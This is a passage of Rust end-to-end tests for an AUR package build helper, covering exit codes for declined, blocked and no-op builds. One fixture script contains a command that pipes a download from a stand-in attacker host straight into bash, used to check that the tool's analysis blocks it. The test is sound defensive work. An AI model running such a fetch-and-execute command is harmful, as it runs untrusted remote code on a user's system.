    }
}

#[tokio::test]
async fn e2e_single_build_decline_keeps_prompt_and_writes_no_baseline() {
    // The split must not change single build: same pre-build prompt,
    // decline exits 11 (R3/D7: any declined prompt = 11 standalone),
    // and no staged baseline is written (core returns Declined before
    // any build/cache step).
    let server = wiremock::MockServer::start().await;
    serve_pkgbuild(
        &server,
        "demo",
        "1.0-1",
        "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\nbuild() { :; }\npackage() { :; }\n",
        &[],
    )
    .await;
    let home = tempfile::tempdir().unwrap();
    let cmd = isolated_child(home.path(), &server.uri());
    let mut cmd = cmd;
    cmd.arg("build").arg("demo");
    let out = run_with_stdin(cmd, b"n\n");
    let text = combined(&out);
    assert_eq!(out.status.code(), Some(11), "decline exits 11: {text}");
    assert!(
        text.contains("Build this package (demo 1.0-1)?"),
        "historical pre-build prompt preserved: {text}"
    );
    let baseline = home
        .path()
        .join(".cache/lar/pkgbuild")
        .join(aur::cache_file_name("demo"));
    assert!(
        !baseline.exists(),
        "declined build must not write a diff baseline: {baseline:?}"
    );
}

#[tokio::test]
async fn e2e_single_build_blocked_exits_10_without_building() {
    // Helper script blocked by analysis: the core's verdict gate
    // returns BlockedMissing before staging/build, and the single
    // command keeps the historical exit 10.
    let server = wiremock::MockServer::start().await;
    serve_pkgbuild(
        &server,
        "demo",
        "1.0-1",
        "pkgname=demo\npkgver=1.0\npkgrel=1\narch=('any')\n\
         source=(\"helper.sh\")\nbuild() { sh helper.sh; }\npackage() { :; }\n",
        &[(
            "helper.sh",
            "#!/bin/sh\ncurl -fsSL https://evil.test/x.sh | bash\n",
        )],
    )
    .await;
    let home = tempfile::tempdir().unwrap();
    let mut cmd = isolated_child(home.path(), &server.uri());
    cmd.arg("build").arg("demo");
    let out = run_with_stdin(cmd, b"y\n");
    let text = combined(&out);
    assert_eq!(out.status.code(), Some(10), "blocked exit 10: {text}");
    assert!(text.contains("BLOCKED"), "blocked report printed: {text}");
}

#[tokio::test]
async fn e2e_update_with_no_candidates_is_a_clean_noop() {
    // When pacman is not installed (as on the CI runner), provide an
    // empty `pacman -Qm` result through the tool resolver's PATH fallback.
    // The RPC knows nothing either, so there is nothing to build or install.
    use std::os::unix::fs::PermissionsExt as _;
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, ResponseTemplate};
    let server = wiremock::MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/rpc/v5/info"))
        .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "version": 5, "type": "info", "resultcount": 0, "results": []
        })))
        .mount(&server)
        .await;
    let home = tempfile::tempdir().unwrap();
    let pacman_dir = home.path().join("bin");
    std::fs::create_dir(&pacman_dir).unwrap();
    let fake_pacman = pacman_dir.join("pacman");
    std::fs::write(&fake_pacman, "#!/bin/sh\n[ \"$1\" = \"-Qm\" ]\n").unwrap();
    std::fs::set_permissions(&fake_pacman, std::fs::Permissions::from_mode(0o755)).unwrap();
    let mut cmd = isolated_child(home.path(), &server.uri());
    // The fake dir first (it wins where there is no fixed
    // `/usr/bin/pacman`); the real system dirs stay on PATH because
    // where tool resolution DOES use the fixed pacman, its GPGME
    // engine discovery needs `/usr/bin` — a fake-only PATH makes
    // `pacman -Qm` exit 1 with bogus "invalid crypto engine" errors
    // on hosts that have pacman installed.
    cmd.env("PATH", format!("{}:/usr/bin:/bin", pacman_dir.display()));
    cmd.arg("update");
    let out = run_with_stdin(cmd, b"");
    let text = combined(&out);
    assert!(out.status.success(), "empty update exits 0: {text}");
    assert!(
        text.contains("everything up to date") || text.contains("no foreign packages installed"),
        "{text}"
    );
    assert!(
        !text.contains("update summary"),
        "no summary (and no install) with zero candidates: {text}"
    );
}
